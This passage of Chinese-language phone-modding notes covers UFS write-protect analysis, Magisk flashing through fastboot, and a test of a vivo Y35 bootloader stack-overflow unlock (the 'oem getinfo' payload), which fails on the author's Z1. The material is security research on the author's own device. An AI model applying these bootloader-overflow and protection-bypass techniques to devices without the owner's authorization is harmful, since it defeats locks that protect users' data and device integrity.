`byte0 = WPF(bit0) | (WPT(bits1-2)<<1)`（WPT: 0=NV, 1=P, 2=NV-AWP）；
`bytes 4-11 = 起始 LBA (BE u64)`，`bytes 12-15 = 长度 (BE u32, 4K 块数)`；`addr=0,len=0` = 整 LUN（U-Boot 的写法）。

| LUN | 设备 | DATA LENGTH | 条目 |
|---|---|---|---|
| 0 | sda（UFS_BOOT 头，Boot LUN A，4MB） | 0x10 | 1 条：WPF=1 WPT=2(NV-AWP) addr=0 len=0 → 整 LUN 保护 |
| 1 | sdb（Boot LUN B，4MB） | 0x10 | 1 条全 0（未启用） |
| 2 | sdc（128GB 主 LUN） | 0x20 | 条目0：WPF=1 WPT=2(NV-AWP) addr=0x3b000 len=0x22b800 → **[241664, 2516991]**（sec1…super，含 lk/lk2/boot/dtbo/tee1/tee2/super）；条目1：WPF=1 WPT=2 addr=0x37800 len=0x800 → **[227328, 229375]**（seccfg） |
| 3–7 | 不存在 | — | result=0x0009（无效 LUN） |

RPMB write counter = `0x806f`。与 O_DIRECT「读原样→写回原位」探测的边界完全一致（Sense 7/ASC 0x27）。
见 §10.1 的 dd page-cache 坑：要同步结果必须 O_DIRECT。

### 12.4 结论

- 条目是 **NV-AWP 型、WPF=1**（上电后仍保持/重新置位，冷重启验证过），要清除需要
  **SEC_CONF_WRITE(0x0006) + 用 RPMB key 算的 HMAC**；key 只在 TEE（Trustonic）里，拿不到 → 清不了。
- 这也解释了为什么解锁后 fastboot 刷 boot 当时 OKAY、后来 boot 又写不进（NV-AWP 上电重新置位）。
- 所以解锁阶段改走 GPT 重定向（§9.5）；**2026-12-30 已把 GPT 还原并跑回原厂 LK（§11.1）**，SWP 不影响解锁/root。


### 12.5 以后怎么更新 Magisk 镜像（boot 在 SWP 保护区里）

- 内核里直接写 boot（dd / Magisk App「直接安装」）会被 UFS 返回 DATA PROTECT（§12.3 的 [241664,2516991] 覆盖了 boot 386688–411263）。
- **但 fastboot 的 `flash:boot` 照样能写**：实测（WPF=1 时）把 boot 尾部 padding 的一个 0 改成 0xAA，
  `flash:boot` 返回 OKAY → 重启后 `dd` 读 boot 分区该字节 = 0xAA；刷回原镜像后恢复 0x00。
  （LK 的刷机路径自己处理了 SWP；RPMB write counter 在几次 fastboot 刷机期间涨了 15，疑似 LK 做了认证的 SEC_CONF_WRITE。）
- 更新流程：Magisk App → 安装 → 「选择并修补一个文件」得到 `magisk_patched-*.img`
  → `python tools/z1_fb_flash.py boot <magisk_patched.img> --reboot`（走 UsbDk fastboot，实测 OKAY）。
  不要用「直接安装（推荐）」——它从 Android 里写 boot 会失败。


---

## 13. 与 vivo Y35 的 LK 栈溢出（`oem getinfo`）对比：Z1 不适用（2026-12-30 实测）

vivo Y35（PD2230，13.0.23.18.W10）的 LK 有个 `oem getinfo  ` 命令，handler 用 `strcpy` 把参数拷到栈上
（44 字节到 saved LR），可以覆盖返回地址跳到「写 seccfg lock_state=3」的 gadget，纯原厂 LK 就能解锁。
在 Z1 上核对同款手段（静态 + fastboot 实测）：

**静态**（原厂 LK，`lk2_split/lk.bin`，基址 `0x4c400000`）：
- 整份 lk.bin 里 **没有 `oem getinfo` 字符串**（`b'oem getinfo'` 0 命中）。
- fastboot 注册表（`fastboot_init` @ `0x4c42daa0` 一带）注册的命令：
  `download:`、`getinfo`、`dumpinfo`、`veify`、`verify`、`oem p2u`、`oem dump_pllk_log`、`oem off-mode-charge`、
  `oem get_socid`、`oem scp_status`、`oem scp_log_thru_ap_uart`、`oem usb2jtag`、`oem bspdebug `、
  `oem ultraflash:`、`oem ultraflash_en`、`oem printk-ratelimit`、`oem reboot-edl/bootloader/recovery/fastboot`、
  `oem memtest`、`continue` 等 —— 没有 Y35 的入口。

**fastboot 实测**（`adb reboot bootloader` → `0e8d:201c`；LK 戳 `k6889v1_64-13a7321-20240222114053-20260128173721`；
裸 bulk OUT `0x01` / IN `0x81`）：

| 发送 | 返回 |
|---|---|
| `getvar:version-bootloader` | `OKAYk6889v1_64-13a7321-20240222114053-20260128173721` |
| `getvar:unlocked` / `secure` | `OKAYyes` / `OKAYno` |
| `oem getinfo  ` + 35×`A`（Y35 Ctrl35 载荷） | `FAILunknown command` |
| `getinfo`（空参） | `DATASIZE00000000` |
| `getinfo ` + 20×`A` | `DATASIZE00000000`（和空参一样，没崩） |
| `dumpinfo` | `FAILdata invalid size` |
| `oem get_socid` | `INFOdump socid…INFO…INFO87F23034…INFO85D02D12…INFOfinish dumpOKAY` |
| `continue` | `OKAY`（回系统） |

结论：Z1 没有 Y35 那种 `oem getinfo` 栈溢出，「第二种解锁方式」不成立；
Z1 的解锁仍走 §9 的临时 root + 补丁 LK + `veify unlock` 路径（且如 §11.1 现在已还原原厂 LK、解锁保持）。
